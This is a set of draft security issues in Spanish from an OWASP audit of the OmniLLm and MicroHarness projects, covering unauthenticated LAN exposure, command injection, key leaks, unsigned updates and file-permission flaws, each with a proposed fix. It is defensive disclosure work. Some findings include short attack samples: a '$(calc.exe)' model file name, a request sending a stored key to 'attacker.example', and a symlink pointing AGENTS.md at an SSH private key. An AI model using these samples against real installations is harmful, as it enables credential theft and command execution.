# Issues P2 y P3 — auditoría OWASP del 2026-12-13

Desde OmniLLm v1.0.4 (`2130216`), `micro_harness/` vive en el submódulo `external/MicroHarness`
(`cobraneeo/MicroHarness`). Por eso las issues van a dos repos:

- **OmniLLm** (backend, motores, instalador, build): enlaces fijados a `7c381cd`.
- **MicroHarness** (agente, middleware, secretos, actualizador): enlaces fijados a `2ede423`,
  el commit al que apunta el submódulo.

Todos los hallazgos se volvieron a comprobar sobre esos commits antes de redactarlos.

Etiqueta sugerida en todas: `security`. Prioridad: P2 = próximo ciclo, P3 = planificado.

**Sobre las P1 ya abiertas:**
- **#15 (MCP sin aprobación) ya está corregida** en MicroHarness `2ede423`: el modo de permisos por defecto («balanced», `permissions.py`) pide confirmación para todo lo que no es lectura, herramientas MCP incluidas. Se puede cerrar con un comentario.
- #16 y #17 siguen abiertas en el código actual.

---

# OmniLLm

## O1 · P2

**Título**

```
Los motores se exponen en la LAN sin clave cuando se activa el acceso externo (SEG-010)
```

**Descripción**

```markdown
## Qué pasa

Con «acceso externo» activado y sin API key, OmniLLm solo muestra un aviso y lanza el motor igualmente:

- Strata recibe `--no-api-key` explícitamente ([`backend/engines/strata.py#L253`](https://github.com/cobraneeo/OmniLLm/blob/7c381cd3ac25b7e31b18795ef00605709001877b/backend/engines/strata.py#L253); aviso en [`#L261`](https://github.com/cobraneeo/OmniLLm/blob/7c381cd3ac25b7e31b18795ef00605709001877b/backend/engines/strata.py#L261)).
- Ollama no tiene autenticación y se enlaza a la IP pública con `OLLAMA_HOST` ([`backend/engines/ollama.py#L85`](https://github.com/cobraneeo/OmniLLm/blob/7c381cd3ac25b7e31b18795ef00605709001877b/backend/engines/ollama.py#L85)); su API permite descargar, crear y borrar modelos.

El propio Strata avisa de que sin clave «anyone who can reach this port can use the model and its tools (they can read and change files on this computer)».

## Por qué importa

Cualquier equipo de la red puede usar el modelo (consume la GPU) y, en los motores que exponen herramientas o gestión de modelos, actuar sobre el equipo (OWASP A02/A07; CWE-306).

## Propuesta

1. Al activar el acceso externo, generar una clave (`secrets.token_urlsafe(32)`) si no hay una, y no lanzar sin clave salvo confirmación explícita del usuario.
2. Para Ollama, que no tiene autenticación, desaconsejar el acceso externo en la UI o ponerlo detrás de un proxy con token.

## Hecho cuando

- [ ] Con acceso externo y sin clave, OmniLLm genera una o pide confirmación antes de lanzar.
- [ ] Con acceso local todo sigue igual.

Encontrado en la auditoría OWASP del 2026-12-13 (SEG-010).
```

## O2 · P2

**Título**

```
Inyección de órdenes al lanzar vLLM por WSL con nombres de modelo especiales (SEG-006)
```

**Descripción**

```markdown
## Qué pasa

El lanzamiento por WSL construye `["wsl", "--", vllm_bin, "serve", model_arg, ...]` ([`backend/engines/vllm.py#L170-L177`](https://github.com/cobraneeo/OmniLLm/blob/7c381cd3ac25b7e31b18795ef00605709001877b/backend/engines/vllm.py#L170-L177); la comprobación de versión hace lo mismo en [`#L83`](https://github.com/cobraneeo/OmniLLm/blob/7c381cd3ac25b7e31b18795ef00605709001877b/backend/engines/vllm.py#L83)). `wsl --` entrega la línea al shell por defecto de la distribución, que expande `$(...)`, `;` y comillas invertidas. El instalador depende de esa expansión: guarda `vllm_wsl_python = "$HOME/.omnillm-vllm/bin/vllm"`.

Para un modelo en `C:\models\$(calc.exe).gguf` el argv queda:

    ['wsl', '--', '$HOME/.omnillm-vllm/bin/vllm', 'serve', '/mnt/c/models/$(calc.exe).gguf', ...]

## Por qué importa

`$`, `(`, `)` y `;` son válidos en nombres de fichero de Windows. Un modelo con ese nombre (descargado de un repo de Hugging Face o encontrado en una carpeta escaneada) ejecuta órdenes en WSL al lanzarlo con vLLM, y desde ahí `.exe` de Windows por interop. Las rutas con espacios también se rompen por la misma causa (OWASP A05; CWE-78).

No se ha podido probar en Windows: es probable, no confirmado.

## Propuesta

1. Usar `wsl --exec` (`-e`), que no pasa por el shell, y expandir `$HOME` en Python una sola vez (por ejemplo con `wsl -e sh -c 'printf %s "$HOME"'`).
2. Si hace falta el shell, `bash -lc` con cada argumento pasado por `shlex.quote`.

## Hecho cuando

- [ ] Probado en Windows con un modelo cuyo nombre contenga `$(...)` y otro con espacios: el primero no ejecuta nada y los dos arrancan.
- [ ] Test del argv generado.

Encontrado en la auditoría OWASP del 2026-12-13 (SEG-006).
```

## O3 · P3

**Título**

```
Claves de API que siguen en claro en el backend (presets, vista previa, Basalt, conectores)
```

**Descripción**

```markdown
## Qué pasa

#6 enmascaró las claves de los proveedores, pero en el backend quedan estos casos:

- **Basalt** recibe `--api-key <clave>` en la línea de órdenes, visible con `ps` ([`backend/engines/basalt.py#L191`](https://github.com/cobraneeo/OmniLLm/blob/7c381cd3ac25b7e31b18795ef00605709001877b/backend/engines/basalt.py#L191)). Ya recibe también `BASALT_API_KEY`.
- **`/api/engines/preview`** devuelve `argv` sin enmascarar ([`backend/main.py#L278`](https://github.com/cobraneeo/OmniLLm/blob/7c381cd3ac25b7e31b18795ef00605709001877b/backend/main.py#L278)); con Basalt incluye la clave.
- **Presets**: `LaunchConfig.api_key` se guarda tal cual en `presets.json` y `GET /api/presets` la devuelve ([`backend/main.py#L495`](https://github.com/cobraneeo/OmniLLm/blob/7c381cd3ac25b7e31b18795ef00605709001877b/backend/main.py#L495)).
- **Conectores de clientes**: `/api/clients/configure` devuelve en `preview` la clave escrita en la configuración de OpenCode y dsh ([`backend/services/client_connectors.py#L187`](https://github.com/cobraneeo/OmniLLm/blob/7c381cd3ac25b7e31b18795ef00605709001877b/backend/services/client_connectors.py#L187), [`#L267`](https://github.com/cobraneeo/OmniLLm/blob/7c381cd3ac25b7e31b18795ef00605709001877b/backend/services/client_connectors.py#L267)), y esos ficheros se crean con los permisos por defecto.

## Por qué importa

Cualquier proceso local, otro usuario del equipo o quien llegue a la API (#16) puede leer las claves de los motores (OWASP A04/A09; CWE-312, CWE-200, CWE-214).

## Propuesta

1. Basalt: pasar la clave solo por `BASALT_API_KEY` y quitar `--api-key`.
2. `/preview`: enmascarar `argv` igual que `format_cmd_preview`.
3. Presets: guardar la clave en el `SecretStore` o enmascararla al devolverla, con el mismo patrón que los proveedores.
4. Conectores: enmascarar la clave en `preview` y escribir los ficheros con `os.open(path, flags, 0o600)`.

## Hecho cuando

- [ ] Ninguna respuesta de la API ni ningún argv contiene una clave completa (tests).
- [ ] `presets.json` no guarda claves en claro.

Encontrado en la auditoría OWASP del 2026-12-13 (SEG-009).
```

## O4 · P3

**Título**

```
Robustez: un GGUF manipulado tumba el listado de modelos y hay descargas sin tiempo límite
```

**Descripción**

```markdown
## Qué pasa

**GGUF recursivo.** `skip_array()` se llama a sí misma para arrays de arrays (tipo 9) sin límite de profundidad, y el `except` no incluye `RecursionError` ([`backend/services/model_scanner.py#L130-L147`](https://github.com/cobraneeo/OmniLLm/blob/7c381cd3ac25b7e31b18795ef00605709001877b/backend/services/model_scanner.py#L130-L147), [`#L188`](https://github.com/cobraneeo/OmniLLm/blob/7c381cd3ac25b7e31b18795ef00605709001877b/backend/services/model_scanner.py#L188)). Un `.gguf` de unos 80 KB con 5000 niveles de anidación hace que `GET /api/models/local` devuelva 500; también afecta a `/api/models/rescan` y `/api/models/compatible`.

**Sin tiempo límite.** `httpx` con `timeout=None` en el proxy de chat ([`backend/main.py#L594`](https://github.com/cobraneeo/OmniLLm/blob/7c381cd3ac25b7e31b18795ef00605709001877b/backend/main.py#L594)) y en la descarga de instaladores de motores ([`backend/services/engine_installer.py#L364`](https://github.com/cobraneeo/OmniLLm/blob/7c381cd3ac25b7e31b18795ef00605709001877b/backend/services/engine_installer.py#L364)). Un servidor que deja de responder deja colgado el hilo o el stream indefinidamente.

## Por qué importa

Un solo fichero en una carpeta de modelos (descargado de un tercero) inutiliza el listado de modelos hasta que se borra, y una descarga colgada bloquea la instalación sin error (OWASP A10; CWE-674, CWE-400).

## Propuesta

1. Pasar la profundidad a `skip_array` y cortar a partir de 8; capturar `RecursionError` junto a `ValueError`, y aislar el error por fichero dentro del escáner.
2. `httpx.Timeout(connect=10.0, read=300.0, write=30.0, pool=10.0)` en lugar de `timeout=None`.

## Hecho cuando

- [ ] Test con un GGUF de arrays anidados: el escáner lo marca como inválido y lista el resto.
- [ ] Ninguna llamada de `httpx` del backend usa `timeout=None`.

Encontrado en la auditoría OWASP del 2026-12-13 (SEG-013, SEG-014).
```

## O5 · P3

**Título**

```
Cadena de suministro: dependencias de Python sin fijar e instaladores sin firma de código
```

**Descripción**

```markdown
## Qué pasa

- Los `requirements*.txt` solo usan `>=` (por ejemplo `fastapi>=0.115.0`) y no hay lockfile con hashes: cada build puede empaquetar versiones distintas ([`requirements.txt`](https://github.com/cobraneeo/OmniLLm/blob/7c381cd3ac25b7e31b18795ef00605709001877b/requirements.txt)).
- En el workflow, `choco install innosetup -y` y `pip install PyGObject || true` van sin versión ([`.github/workflows/build-installers.yml#L46`](https://github.com/cobraneeo/OmniLLm/blob/7c381cd3ac25b7e31b18795ef00605709001877b/.github/workflows/build-installers.yml#L46), [`#L118`](https://github.com/cobraneeo/OmniLLm/blob/7c381cd3ac25b7e31b18795ef00605709001877b/.github/workflows/build-installers.yml#L118)).
- Los instaladores no se firman: ni Authenticode en Windows ni firma y notarización en macOS.

Lo que ya está bien: las Actions están fijadas a SHA y las releases publican `SHA256SUMS` y attestation de procedencia.

## Por qué importa

Una versión nueva y maliciosa de cualquier dependencia (o de sus dependencias) entra en el siguiente build sin que nadie la revise, y los usuarios no pueden comprobar quién firmó el instalador (OWASP A03; CWE-1357).

## Propuesta

1. Generar un lock con hashes (`uv pip compile --generate-hashes requirements.txt -o requirements.lock`) e instalar en el workflow con `pip install --require-hashes -r requirements.lock`.
2. Fijar la versión de Inno Setup y de PyGObject en el workflow.
3. Firmar los instaladores (certificado de firma de código en Windows; Developer ID y notarización en macOS).
4. Añadir `pip-audit` sobre el lock en CI.

## Hecho cuando

- [ ] El build instala desde un lock con hashes.
- [ ] Las herramientas del build tienen versión fija.
- [ ] Los instaladores de Windows y macOS están firmados.

Encontrado en la auditoría OWASP del 2026-12-13 (SEG-016).
```

---

# MicroHarness

## M1 · P2

**Título**

```
La firma de las actualizaciones está implementada pero desactivada (clave pública vacía)
```

**Descripción**

```markdown
## Qué pasa

El actualizador verifica el SHA-256 de lo descargado contra `SHA256SUMS` o el `digest` de la API de GitHub, y tiene verificación Ed25519 de `SHA256SUMS.sig` ([`micro_harness/updater.py#L556-L579`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/updater.py#L556-L579)). Pero la clave pública está vacía:

    # micro_harness/updater.py#L28
    RELEASE_SIGNING_PUBLIC_KEY_B64 = ""

([enlace](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/updater.py#L28))

Sin clave pública, el instalador y sus hashes vienen de la misma release, así que solo protegen el transporte. En modo código fuente la actualización es `git pull --ff-only origin main` del remoto configurado, sin verificar tag ni firma ([`#L689`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/updater.py#L689)).

Afecta también a OmniLLm, que usa este actualizador y desde la v1.0.4 descarga el runtime de MicroHarness por esta vía.

## Por qué importa

Quien consiga publicar en las releases (token de Actions filtrado, cuenta comprometida) sube un instalador malicioso con un `SHA256SUMS` coherente, y la app lo instala: sola si el usuario activó la instalación automática (desactivada por defecto), o al pulsar «Actualizar» (OWASP A08; CWE-494, CWE-347).

## Propuesta

1. Generar el par Ed25519, guardar la clave privada solo en el secreto `RELEASE_ED25519_PRIVATE_KEY` del workflow (que ya la usa) y fijar la pública en `RELEASE_SIGNING_PUBLIC_KEY_B64` de MicroHarness y OmniLLm. Con clave configurada, el código ya rechaza releases sin firma válida.
2. Modo código: `git fetch` del tag concreto, `git verify-tag` contra una clave fijada y `git merge --ff-only <tag>`.

## Hecho cuando

- [ ] `RELEASE_SIGNING_PUBLIC_KEY_B64` tiene la clave real en los dos repos.
- [ ] Una release sin `SHA256SUMS.sig` o con firma incorrecta no se instala (test).

Encontrado en la auditoría OWASP del 2026-12-13 (SEG-008).
```

## M2 · P2

**Título**

```
La clave guardada de un proveedor se envía a la URL que indique la petición
```

**Descripción**

```markdown
## Qué pasa

`POST /api/agent/providers/{id}/test` ([`micro_harness/router.py#L163`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/router.py#L163)) toma `base_url` del cuerpo de la petición, pero si la clave no viene o viene enmascarada usa la guardada ([`#L174-L178`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/router.py#L174-L178)). Después hace un GET con `Authorization: Bearer <clave>` ([`micro_harness/providers.py#L363`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/providers.py#L363)), siguiendo redirecciones ([`#L375`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/providers.py#L375)), y devuelve hasta 300 caracteres de la respuesta.

`PUT /api/agent/config` tiene la misma variante: si cambia solo `base_url` y la clave llega enmascarada, se conserva la guardada ([`micro_harness/engine.py#L193`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/engine.py#L193)) y la siguiente ejecución la envía a la URL nueva.

Reproducido con un transporte simulado: `{"base_url": "https://attacker.example/x?"}` envió `GET https://attacker.example/x?/v1/models` con `authorization: Bearer <clave guardada>`.

## Por qué importa

Elude el enmascarado de claves de #6 sin conocer la clave. Lo puede hacer quien llegue a la API: un proceso local, el propio agente mediante `bash` aprobado, o la red con #16. Una web en otro puerto de localhost no puede, porque el cuerpo JSON obliga a *preflight* (OWASP A01/A04; CWE-522, CWE-918).

## Propuesta

1. No reutilizar la clave guardada si la URL cambia:

       same_url = body is None or body.base_url in (None, ucfg.base_url if ucfg else None)
       api_key = incoming_key if (incoming_key and not is_masked_or_empty(incoming_key)) else (ucfg.api_key if (ucfg and same_url) else "")

2. Lo mismo en `save_config`: si cambia `base_url`, exigir la clave de nuevo.
3. `follow_redirects=False` en la prueba de conexión.

## Hecho cuando

- [ ] Probar un proveedor con otra `base_url` y la clave enmascarada no envía la clave guardada (test).
- [ ] Cambiar `base_url` en la configuración sin dar la clave la borra o pide una nueva.

Encontrado en la auditoría OWASP del 2026-12-13 (SEG-005).
```

## M3 · P2

**Título**

```
El middleware local acepta un Origin de otro puerto de localhost
```

**Descripción**

```markdown
## Qué pasa

`LocalOnlyMiddleware` compara solo el nombre del host: `host_name()` descarta el puerto ([`micro_harness/local_only.py#L29-L39`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/local_only.py#L29-L39)), así que `Origin: http://localhost:3000` se acepta como propio. Entre puertos distintos de localhost el navegador envía `Sec-Fetch-Site: same-site`, que no es `cross-site`, y también pasa ([`#L59-L65`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/local_only.py#L59-L65)).

Comprobado: `POST /api/engines/stop` con `Origin: http://localhost:3000` devuelve 200, y un WebSocket a `/ws/logs` con ese Origin se acepta.

## Por qué importa

Una página servida en otro puerto local (un servidor de desarrollo, la UI web de un motor, cualquier app local con XSS) puede:

- lanzar los POST sin cuerpo: parar motores, instalar motores, reescribir la configuración de OpenCode o dsh (`/api/clients/configure/{client}`), aplicar actualizaciones, probar un servidor MCP;
- leer logs y telemetría por WebSocket.

Lo que lleva cuerpo JSON sigue bloqueado por el *preflight* (OWASP A01; CWE-346, CWE-352).

## Propuesta

1. Pasar al middleware el origen exacto del servidor (`scheme://host:port`, con el puerto real de uvicorn) y comparar el Origin completo.
2. Aceptar solo `Sec-Fetch-Site` igual a `same-origin` o `none` cuando la cabecera venga.

## Hecho cuando

- [ ] Una petición con `Origin` de otro puerto recibe 403, también en WebSocket (tests).
- [ ] La UI propia y la ventana de pywebview siguen funcionando.

Encontrado en la auditoría OWASP del 2026-12-13 (SEG-002).
```

## M4 · P2

**Título**

```
Las herramientas se pueden ejecutar aunque estén desactivadas en la configuración
```

**Descripción**

```markdown
## Qué pasa

`enable_core_tools` y `enable_mcp` solo quitan las herramientas de la lista que se ofrece al modelo ([`micro_harness/engine.py#L301-L310`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/engine.py#L301-L310)). En el punto de ejecución no se comprueba:

- una llamada a una herramienta core se ejecuta igualmente ([`#L1164`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/engine.py#L1164));
- `call_tool` de MCP solo mira si el servidor está habilitado, y `_tool_map` no se vacía al desactivar MCP ([`micro_harness/mcp_client.py#L419`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/mcp_client.py#L419)).

El sistema de permisos nuevo sigue pidiendo confirmación para escribir y ejecutar. Pero las lecturas (`read`, `list_dir`, `glob`, `grep`) se ejecutan sin preguntar en el modo «balanced», y `bash`/`write`/`edit` también si el usuario marcó alguna vez «permitir siempre» o usa el modo `allow_all`.

## Por qué importa

El usuario desactiva las herramientas para trabajar con un repo poco fiable y cree que el agente no puede tocar nada. Los modelos emiten a veces llamadas a herramientas que no se les ofrecieron (porque las vieron en el historial, o por inyección), y se ejecutan (OWASP LLM06; CWE-863).

## Propuesta

1. Rechazar cualquier nombre de herramienta que no esté en la lista ofrecida en ese turno:

       offered = {t["function"]["name"] for t in tools}
       if fn_name not in offered:
           ok, output = False, f"Herramienta no disponible en este turno: {fn_name}"

2. Vaciar `_tool_map` cuando `enable_mcp` es `False`.

## Hecho cuando

- [ ] Con `enable_core_tools=False`, una llamada a `read` o `bash` del modelo no se ejecuta (test con modelo simulado).
- [ ] Con `enable_mcp=False`, una llamada a una herramienta MCP ya descubierta no se ejecuta.

Encontrado en la auditoría OWASP del 2026-12-13 (SEG-004).
```

## M5 · P3

**Título**

```
Secretos en claro que quedan: servidores MCP, almacén en Windows y macOS
```

**Descripción**

```markdown
## Qué pasa

- **Servidores MCP**: `GET /api/agent/mcp` devuelve `env` y `headers` en claro, por ejemplo `GITHUB_TOKEN` o `Authorization` ([`micro_harness/router.py#L248-L250`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/router.py#L248-L250)), y `mcp_servers.json` los guarda en claro ([`micro_harness/mcp_client.py#L287`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/mcp_client.py#L287)).
- **`keyring` no es dependencia**: `secrets.py` intenta `import keyring` ([`micro_harness/secrets.py#L100`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/secrets.py#L100)), pero no está en `requirements.txt`. En Windows no hay otra vía al almacén del sistema, así que las claves acaban en `.secrets.json` en claro.
- **macOS**: la vía de respaldo pasa la clave por la línea de órdenes, `security add-generic-password ... -w <valor>` ([`#L155`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/secrets.py#L155)), visible con `ps` mientras se ejecuta.

## Por qué importa

Los tokens de los servidores MCP suelen dar acceso a GitHub, bases de datos o servicios en la nube. Cualquier proceso local o quien llegue a la API (#16) los lee (OWASP A04; CWE-312, CWE-214).

## Propuesta

1. Guardar los valores de `env` y `headers` de MCP en el `SecretStore` y devolverlos enmascarados, con el mismo patrón que las claves de proveedores.
2. Añadir `keyring` a `requirements.txt` y a la configuración de PyInstaller.
3. macOS: usar `keyring` o pasar el valor por stdin en lugar de `-w <valor>`.

## Hecho cuando

- [ ] `GET /api/agent/mcp` no devuelve valores de `env`/`headers` completos (test).
- [ ] En Windows las claves se guardan en el Administrador de credenciales.

Encontrado en la auditoría OWASP del 2026-12-13 (SEG-009).
```

## M6 · P3

**Título**

```
Ficheros: AGENTS.md por symlink fuera del workspace, enlaces duros y permisos por defecto
```

**Descripción**

```markdown
## Qué pasa

**Ficheros de instrucciones por symlink.** `find_project_instruction_files` y `load_project_instructions` leen `AGENTS.md`, `CLAUDE.md` y `.pi/SYSTEM.md` siguiendo symlinks, sin comprobar que el destino esté dentro del workspace ([`micro_harness/prompts.py#L66-L95`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/prompts.py#L66-L95)). La puerta de confianza solo muestra el nombre del fichero.

**Enlaces duros y carreras.** `_resolve_path` resuelve symlinks ([`micro_harness/tools.py#L147`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/tools.py#L147)), pero un enlace duro dentro del workspace a un fichero exterior pasa la comprobación y se lee o se sobrescribe (comprobado). Entre la comprobación y la escritura ([`#L211`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/tools.py#L211), [`#L239`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/tools.py#L239)) otro proceso puede cambiar un componente por un symlink.

**Permisos.** El directorio del agente y las sesiones se crean con los permisos por defecto, 0755 y 0644 ([`micro_harness/engine.py#L97`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/engine.py#L97), [`micro_harness/sessions.py#L37`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/sessions.py#L37), [`#L59`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/sessions.py#L59)). Las sesiones contienen el contenido de ficheros leídos y la salida de órdenes. `.secrets.json` se escribe y después se cambia a 0600, con una ventana breve ([`micro_harness/secrets.py#L89-L92`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/secrets.py#L89-L92)).

## Por qué importa

- Un repo con `AGENTS.md -> ../../.ssh/id_ed25519` (git guarda symlinks): si el usuario confía en el workspace, la clave privada entra en el prompt de sistema y se envía al proveedor del modelo.
- Los enlaces duros no viajan con git; hace falta que ya existan (un `.tar` extraído, otro proceso).
- En Linux o macOS con varios usuarios, las sesiones son legibles por los demás.

(OWASP A01, LLM02; CWE-59, CWE-367, CWE-276.)

## Propuesta

1. Ficheros de instrucciones: `resolve()` + `is_relative_to(workspace)`, rechazando symlinks. Opcional: ligar la confianza al hash del contenido para volver a preguntar si cambia.
2. Escritura: abrir con `os.open(..., os.O_NOFOLLOW)` y comprobar `os.fstat(fd).st_nlink == 1`, o escribir a un temporal en el mismo directorio y `os.replace`.
3. Permisos: directorio del agente con 0700 y ficheros creados con `os.open(path, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)`.

## Hecho cuando

- [ ] Un `AGENTS.md` que es un symlink a fuera del workspace no se carga (test).
- [ ] `write`/`edit` rechazan un enlace duro a un fichero exterior (test).
- [ ] El directorio del agente y sus ficheros no son legibles por otros usuarios.

Encontrado en la auditoría OWASP del 2026-12-13 (SEG-011, SEG-012, SEG-015).
```

## M7 · P3

**Título**

```
Peticiones de red sin tiempo límite en el agente y el actualizador
```

**Descripción**

```markdown
## Qué pasa

`httpx` con `timeout=None` en:

- la llamada al modelo del agente ([`micro_harness/engine.py#L975`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/engine.py#L975));
- la descarga de actualizaciones ([`micro_harness/updater.py#L622`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/updater.py#L622)).

Además, la espera de una petición de permiso ya no tiene tiempo límite ([`micro_harness/engine.py#L1138`](https://github.com/cobraneeo/MicroHarness/blob/2ede423bd98b106e3b64435c4e966f9d9c68b651/micro_harness/engine.py#L1138)); antes denegaba a los 300 s. No es un fallo de seguridad (sigue sin ejecutar nada mientras espera), pero deja el turno abierto indefinidamente.

## Por qué importa

Un proveedor o un servidor de descargas que deja de responder sin cerrar la conexión deja el turno o la actualización colgados sin error (OWASP A10; CWE-400).

## Propuesta

1. `httpx.Timeout(connect=10.0, read=300.0, write=30.0, pool=10.0)` (para el streaming del modelo, un `read` largo pero finito).
2. Volver a poner un tiempo límite a la espera de permisos, que deniegue al vencer.

## Hecho cuando

- [ ] Ninguna llamada de `httpx` usa `timeout=None`.
- [ ] Una petición de permiso sin respuesta se deniega tras el tiempo configurado.

Encontrado en la auditoría OWASP del 2026-12-13 (SEG-014).
```
